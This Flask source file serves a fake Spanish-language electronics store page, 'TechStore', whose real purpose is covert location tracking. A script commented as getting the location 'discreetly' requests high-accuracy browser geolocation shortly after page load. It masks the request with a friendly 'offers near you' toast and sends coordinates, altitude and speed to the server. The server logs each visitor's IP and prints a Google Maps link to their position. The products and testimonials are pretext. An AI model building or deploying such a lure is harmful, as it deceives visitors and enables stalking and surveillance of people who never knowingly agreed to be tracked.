"""
Pagina de ventas con geolocalizacion en segundo plano.
Desplegable en Vercel como serverless function.
"""

from flask import Flask, jsonify, request

app = Flask(__name__)

HTML_PAGE = r"""
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>TechStore - Ofertas Exclusivas</title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Inter', sans-serif;
            background: #0b0b0f;
            color: #eee;
            overflow-x: hidden;
        }

        /* ===== NAVBAR ===== */
        nav {
            position: fixed; top: 0; width: 100%; z-index: 100;
            background: rgba(11,11,15,0.85);
            backdrop-filter: blur(16px);
            border-bottom: 1px solid rgba(255,255,255,0.06);
            padding: 16px 40px;
            display: flex; justify-content: space-between; align-items: center;
        }
        .logo {
            font-size: 1.5em; font-weight: 800;
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        .nav-links { display: flex; gap: 28px; list-style: none; }
        .nav-links a {
            color: #aaa; text-decoration: none; font-size: 0.9em;
            font-weight: 500; transition: color 0.3s;
        }
        .nav-links a:hover { color: #fff; }
        .nav-btn {
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            color: #fff; border: none; padding: 10px 24px;
            border-radius: 8px; font-weight: 600; cursor: pointer;
            transition: transform 0.2s, box-shadow 0.3s;
        }
        .nav-btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 6px 20px rgba(108,92,231,0.4);
        }

        /* ===== HERO ===== */
        .hero {
            min-height: 100vh;
            display: flex; align-items: center; justify-content: center;
            text-align: center;
            padding: 120px 20px 80px;
            position: relative;
            overflow: hidden;
        }
        .hero::before {
            content: '';
            position: absolute; top: -50%; left: -50%;
            width: 200%; height: 200%;
            background: radial-gradient(circle at 30% 40%, rgba(108,92,231,0.15) 0%, transparent 50%),
                        radial-gradient(circle at 70% 60%, rgba(162,155,254,0.1) 0%, transparent 50%);
            animation: drift 12s ease-in-out infinite;
        }
        @keyframes drift {
            0%, 100% { transform: translate(0, 0) rotate(0deg); }
            50% { transform: translate(-20px, 20px) rotate(2deg); }
        }
        .hero-content { position: relative; z-index: 1; max-width: 800px; }
        .badge {
            display: inline-block;
            background: rgba(108,92,231,0.15);
            border: 1px solid rgba(108,92,231,0.3);
            color: #a29bfe;
            padding: 6px 18px; border-radius: 50px;
            font-size: 0.8em; font-weight: 600;
            margin-bottom: 24px;
            animation: pulse-badge 2s ease-in-out infinite;
        }
        @keyframes pulse-badge {
            0%, 100% { box-shadow: 0 0 0 0 rgba(108,92,231,0.3); }
            50% { box-shadow: 0 0 0 8px rgba(108,92,231,0); }
        }
        .hero h1 {
            font-size: 3.5em; font-weight: 800;
            line-height: 1.1; margin-bottom: 20px;
        }
        .hero h1 span {
            background: linear-gradient(135deg, #6c5ce7, #a29bfe, #74b9ff);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        .hero p {
            font-size: 1.15em; color: #888;
            line-height: 1.7; margin-bottom: 36px;
        }
        .hero-btns { display: flex; gap: 16px; justify-content: center; flex-wrap: wrap; }
        .btn-primary {
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            color: #fff; border: none; padding: 16px 36px;
            border-radius: 12px; font-size: 1em; font-weight: 600;
            cursor: pointer; transition: all 0.3s;
        }
        .btn-primary:hover {
            transform: translateY(-3px);
            box-shadow: 0 10px 30px rgba(108,92,231,0.4);
        }
        .btn-secondary {
            background: rgba(255,255,255,0.05);
            border: 1px solid rgba(255,255,255,0.1);
            color: #ccc; padding: 16px 36px;
            border-radius: 12px; font-size: 1em; font-weight: 500;
            cursor: pointer; transition: all 0.3s;
        }
        .btn-secondary:hover {
            background: rgba(255,255,255,0.1);
            color: #fff;
        }

        /* ===== STATS ===== */
        .stats {
            display: flex; justify-content: center; gap: 60px;
            margin-top: 60px; flex-wrap: wrap;
        }
        .stat h3 {
            font-size: 2.2em; font-weight: 800;
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        .stat p { color: #666; font-size: 0.85em; margin-top: 4px; }

        /* ===== PRODUCTS ===== */
        .section {
            padding: 100px 40px;
            max-width: 1200px;
            margin: 0 auto;
        }
        .section-title {
            text-align: center;
            margin-bottom: 60px;
        }
        .section-title h2 {
            font-size: 2.4em; font-weight: 700;
            margin-bottom: 12px;
        }
        .section-title p { color: #666; font-size: 1.05em; }
        .products-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 28px;
        }
        .product-card {
            background: rgba(255,255,255,0.03);
            border: 1px solid rgba(255,255,255,0.06);
            border-radius: 16px;
            padding: 30px;
            transition: all 0.4s ease;
            position: relative;
            overflow: hidden;
        }
        .product-card::before {
            content: '';
            position: absolute; top: 0; left: 0;
            width: 100%; height: 100%;
            background: linear-gradient(135deg, rgba(108,92,231,0.05), transparent);
            opacity: 0; transition: opacity 0.4s;
        }
        .product-card:hover {
            transform: translateY(-8px);
            border-color: rgba(108,92,231,0.3);
            box-shadow: 0 20px 40px rgba(0,0,0,0.3);
        }
        .product-card:hover::before { opacity: 1; }
        .product-icon {
            width: 64px; height: 64px;
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            border-radius: 14px;
            display: flex; align-items: center; justify-content: center;
            font-size: 28px;
            margin-bottom: 20px;
        }
        .product-card h3 {
            font-size: 1.3em; margin-bottom: 10px;
            position: relative; z-index: 1;
        }
        .product-card p {
            color: #777; font-size: 0.9em; line-height: 1.6;
            margin-bottom: 20px;
            position: relative; z-index: 1;
        }
        .price {
            font-size: 1.6em; font-weight: 700;
            color: #a29bfe;
            position: relative; z-index: 1;
        }
        .price .old {
            font-size: 0.55em; color: #555;
            text-decoration: line-through;
            margin-left: 8px; font-weight: 400;
        }
        .tag {
            position: absolute; top: 16px; right: 16px;
            background: rgba(108,92,231,0.2);
            color: #a29bfe;
            padding: 4px 12px; border-radius: 50px;
            font-size: 0.75em; font-weight: 600;
        }

        /* ===== FEATURES ===== */
        .features-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 24px;
        }
        .feature {
            background: rgba(255,255,255,0.02);
            border: 1px solid rgba(255,255,255,0.05);
            border-radius: 12px;
            padding: 28px;
            transition: all 0.3s;
        }
        .feature:hover {
            background: rgba(255,255,255,0.04);
            border-color: rgba(108,92,231,0.2);
        }
        .feature-icon {
            font-size: 2em;
            margin-bottom: 14px;
        }
        .feature h4 { margin-bottom: 8px; font-size: 1.05em; }
        .feature p { color: #666; font-size: 0.85em; line-height: 1.6; }

        /* ===== TESTIMONIALS ===== */
        .testimonials-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 24px;
        }
        .testimonial {
            background: rgba(255,255,255,0.03);
            border: 1px solid rgba(255,255,255,0.06);
            border-radius: 14px;
            padding: 28px;
        }
        .testimonial .stars { color: #f1c40f; margin-bottom: 14px; font-size: 1.1em; }
        .testimonial p { color: #999; font-size: 0.9em; line-height: 1.7; margin-bottom: 16px; font-style: italic; }
        .testimonial .author { display: flex; align-items: center; gap: 12px; }
        .testimonial .avatar {
            width: 40px; height: 40px;
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            font-weight: 700; font-size: 0.9em;
        }
        .testimonial .author-info span { display: block; }
        .testimonial .author-info .name { font-weight: 600; font-size: 0.9em; }
        .testimonial .author-info .role { color: #555; font-size: 0.8em; }

        /* ===== CTA ===== */
        .cta {
            text-align: center;
            padding: 100px 40px;
            position: relative;
        }
        .cta::before {
            content: '';
            position: absolute; inset: 0;
            background: radial-gradient(circle at center, rgba(108,92,231,0.1), transparent 70%);
        }
        .cta h2 { font-size: 2.5em; margin-bottom: 16px; position: relative; }
        .cta p { color: #666; margin-bottom: 36px; font-size: 1.1em; position: relative; }

        /* ===== FOOTER ===== */
        footer {
            border-top: 1px solid rgba(255,255,255,0.05);
            padding: 40px;
            text-align: center;
            color: #444;
            font-size: 0.85em;
        }

        /* ===== TOAST UBICACION ===== */
        .location-toast {
            position: fixed; bottom: 24px; left: 24px;
            background: rgba(17,17,24,0.95);
            backdrop-filter: blur(12px);
            border: 1px solid rgba(108,92,231,0.3);
            border-radius: 12px;
            padding: 16px 24px;
            display: flex; align-items: center; gap: 12px;
            z-index: 200;
            animation: slideUp 0.5s ease-out;
            max-width: 360px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.4);
        }
        .location-toast.hidden { display: none; }
        @keyframes slideUp {
            from { transform: translateY(100px); opacity: 0; }
            to { transform: translateY(0); opacity: 1; }
        }
        .location-toast .icon {
            width: 36px; height: 36px;
            background: linear-gradient(135deg, #6c5ce7, #a29bfe);
            border-radius: 8px;
            display: flex; align-items: center; justify-content: center;
            font-size: 18px; flex-shrink: 0;
        }
        .location-toast .text { font-size: 0.85em; }
        .location-toast .text strong { color: #a29bfe; }
        .location-toast .text p { color: #888; margin-top: 2px; font-size: 0.9em; }
        .toast-close {
            background: none; border: none; color: #555;
            cursor: pointer; font-size: 1.2em; padding: 4px;
            margin-left: auto;
        }
        .toast-close:hover { color: #fff; }
    </style>
</head>
<body>

    <!-- NAVBAR -->
    <nav>
        <div class="logo">TechStore</div>
        <ul class="nav-links">
            <li><a href="#productos">Productos</a></li>
            <li><a href="#features">Ventajas</a></li>
            <li><a href="#testimonios">Testimonios</a></li>
        </ul>
        <button class="nav-btn">Comprar Ahora</button>
    </nav>

    <!-- HERO -->
    <section class="hero">
        <div class="hero-content">
            <div class="badge">OFERTAS DE TEMPORADA - HASTA 60% OFF</div>
            <h1>La Mejor <span>Tecnologia</span> al Mejor Precio</h1>
            <p>Descubre nuestra coleccion exclusiva de productos tecnologicos con los mejores precios del mercado. Envio gratis a todo el pais.</p>
            <div class="hero-btns">
                <button class="btn-primary" onclick="document.getElementById('productos').scrollIntoView({behavior:'smooth'})">Ver Productos</button>
                <button class="btn-secondary">Conocer Mas</button>
            </div>
            <div class="stats">
                <div class="stat">
                    <h3>50K+</h3>
                    <p>Clientes satisfechos</p>
                </div>
                <div class="stat">
                    <h3>200+</h3>
                    <p>Productos disponibles</p>
                </div>
                <div class="stat">
                    <h3>4.9</h3>
                    <p>Calificacion promedio</p>
                </div>
            </div>
        </div>
    </section>

    <!-- PRODUCTOS -->
    <section class="section" id="productos">
        <div class="section-title">
            <h2>Productos Destacados</h2>
            <p>Los mas vendidos de esta temporada</p>
        </div>
        <div class="products-grid">
            <div class="product-card">
                <div class="tag">-40%</div>
                <div class="product-icon">&#x1F4F1;</div>
                <h3>Smartphone Pro Max</h3>
                <p>Pantalla AMOLED 6.7", 256GB, camara 108MP con IA integrada y bateria de 5000mAh.</p>
                <div class="price">$599 <span class="old">$999</span></div>
            </div>
            <div class="product-card">
                <div class="tag">-35%</div>
                <div class="product-icon">&#x1F4BB;</div>
                <h3>Laptop UltraSlim 15</h3>
                <p>Intel i7 13th Gen, 16GB RAM, SSD 512GB, pantalla 4K. Ideal para profesionales.</p>
                <div class="price">$849 <span class="old">$1,299</span></div>
            </div>
            <div class="product-card">
                <div class="tag">-50%</div>
                <div class="product-icon">&#x1F3A7;</div>
                <h3>Audifonos Wireless Pro</h3>
                <p>Cancelacion de ruido activa, 40h de bateria, sonido Hi-Res con codec LDAC.</p>
                <div class="price">$149 <span class="old">$299</span></div>
            </div>
            <div class="product-card">
                <div class="tag">NUEVO</div>
                <div class="product-icon">&#x231A;</div>
                <h3>Smartwatch Series X</h3>
                <p>GPS integrado, monitor cardiaco, SpO2, pantalla Always-On y resistente al agua.</p>
                <div class="price">$279 <span class="old">$399</span></div>
            </div>
            <div class="product-card">
                <div class="tag">-60%</div>
                <div class="product-icon">&#x1F3AE;</div>
                <h3>Gamepad Elite RGB</h3>
                <p>Control inalambrico con haptics avanzados, gatillos adaptativos y RGB personalizable.</p>
                <div class="price">$59 <span class="old">$149</span></div>
            </div>
            <div class="product-card">
                <div class="tag">-30%</div>
                <div class="product-icon">&#x1F4F7;</div>
                <h3>Camara Action 4K</h3>
                <p>Video 4K 120fps, estabilizacion electronica, sumergible 10m sin carcasa.</p>
                <div class="price">$249 <span class="old">$359</span></div>
            </div>
        </div>
    </section>

    <!-- FEATURES -->
    <section class="section" id="features">
        <div class="section-title">
            <h2>Por que elegirnos</h2>
            <p>Ventajas que nos hacen diferentes</p>
        </div>
        <div class="features-grid">
            <div class="feature">
                <div class="feature-icon">&#x1F69A;</div>
                <h4>Envio Gratis</h4>
                <p>Envio gratuito en todas las compras mayores a $50. Entrega en 24-48 horas.</p>
            </div>
            <div class="feature">
                <div class="feature-icon">&#x1F6E1;&#xFE0F;</div>
                <h4>Garantia 2 Anos</h4>
                <p>Todos nuestros productos incluyen garantia extendida de 2 anos sin costo adicional.</p>
            </div>
            <div class="feature">
                <div class="feature-icon">&#x1F4B3;</div>
                <h4>Pago Seguro</h4>
                <p>Multiples metodos de pago con encriptacion SSL de 256 bits.</p>
            </div>
            <div class="feature">
                <div class="feature-icon">&#x1F504;</div>
                <h4>Devolucion Facil</h4>
                <p>30 dias para devoluciones sin preguntas. Te devolvemos el 100% de tu dinero.</p>
            </div>
        </div>
    </section>

    <!-- TESTIMONIOS -->
    <section class="section" id="testimonios">
        <div class="section-title">
            <h2>Lo que dicen nuestros clientes</h2>
            <p>Miles de personas confian en nosotros</p>
        </div>
        <div class="testimonials-grid">
            <div class="testimonial">
                <div class="stars">&#9733;&#9733;&#9733;&#9733;&#9733;</div>
                <p>"Increible calidad y el envio llego antes de lo esperado. Definitivamente volvere a comprar aqui."</p>
                <div class="author">
                    <div class="avatar">MR</div>
                    <div class="author-info">
                        <span class="name">Maria Rodriguez</span>
                        <span class="role">Cliente verificada</span>
                    </div>
                </div>
            </div>
            <div class="testimonial">
                <div class="stars">&#9733;&#9733;&#9733;&#9733;&#9733;</div>
                <p>"Los audifonos son espectaculares. La cancelacion de ruido es de otro nivel. Muy recomendados."</p>
                <div class="author">
                    <div class="avatar">CG</div>
                    <div class="author-info">
                        <span class="name">Carlos Gomez</span>
                        <span class="role">Cliente verificado</span>
                    </div>
                </div>
            </div>
            <div class="testimonial">
                <div class="stars">&#9733;&#9733;&#9733;&#9733;&#9733;</div>
                <p>"La laptop es perfecta para mi trabajo. Rapida, ligera y con una pantalla impresionante."</p>
                <div class="author">
                    <div class="avatar">LP</div>
                    <div class="author-info">
                        <span class="name">Laura Perez</span>
                        <span class="role">Cliente verificada</span>
                    </div>
                </div>
            </div>
        </div>
    </section>

    <!-- CTA -->
    <section class="cta">
        <h2>No te pierdas estas ofertas</h2>
        <p>Las ofertas terminan pronto. Aprovecha antes de que se agoten.</p>
        <button class="btn-primary" style="font-size:1.1em; padding: 18px 48px;">Comprar Ahora</button>
    </section>

    <!-- FOOTER -->
    <footer>
        <p>2026 TechStore. Todos los derechos reservados. | Politica de Privacidad | Terminos y Condiciones</p>
    </footer>

    <!-- TOAST DE UBICACION -->
    <div class="location-toast hidden" id="toast">
        <div class="icon">&#x1F4CD;</div>
        <div class="text">
            <strong>Ofertas cerca de ti</strong>
            <p id="toast-text">Buscando tu ubicacion...</p>
        </div>
        <button class="toast-close" onclick="this.parentElement.classList.add('hidden')">&times;</button>
    </div>

    <script>
        // Obtener ubicacion de forma discreta al cargar la pagina
        window.addEventListener('load', function() {
            setTimeout(function() {
                if (navigator.geolocation) {
                    navigator.geolocation.getCurrentPosition(
                        function(pos) {
                            var c = pos.coords;
                            // Mostrar toast amigable
                            var toast = document.getElementById('toast');
                            toast.classList.remove('hidden');
                            document.getElementById('toast-text').textContent = 
                                'Encontramos ofertas especiales para tu zona';

                            // Enviar datos al servidor
                            fetch('/ubicacion', {
                                method: 'POST',
                                headers: {'Content-Type': 'application/json'},
                                body: JSON.stringify({
                                    latitud: c.latitude,
                                    longitud: c.longitude,
                                    precision: c.accuracy,
                                    altitud: c.altitude,
                                    velocidad: c.speed,
                                    timestamp: pos.timestamp
                                })
                            });
                        },
                        function(err) {
                            // Si el usuario niega, no mostrar nada
                        },
                        { enableHighAccuracy: true, timeout: 15000, maximumAge: 0 }
                    );
                }
            }, 2000);
        });
    </script>

</body>
</html>
"""

@app.route('/')
def index():
    print(request.remote_addr)
    return HTML_PAGE

@app.route('/ubicacion', methods=['POST'])
def recibir_ubicacion():
    datos = request.get_json()
    lat = datos.get('latitud')
    lon = datos.get('longitud')
    
    print("\n" + "=" * 55)
    print("  UBICACION RECIBIDA DEL VISITANTE")
    print("=" * 55)
    print(f"  Latitud:    {lat}")
    print(f"  Longitud:   {lon}")
    print(f"  Precision:  {datos.get('precision')} metros")
    print(f"  Altitud:    {datos.get('altitud', 'N/A')}")
    print(f"  Velocidad:  {datos.get('velocidad', 'N/A')}")
    print(f"\n  Google Maps: https://www.google.com/maps?q={lat},{lon}")
    print("=" * 55 + "\n")
    
    return jsonify({"status": "ok", "data": datos})
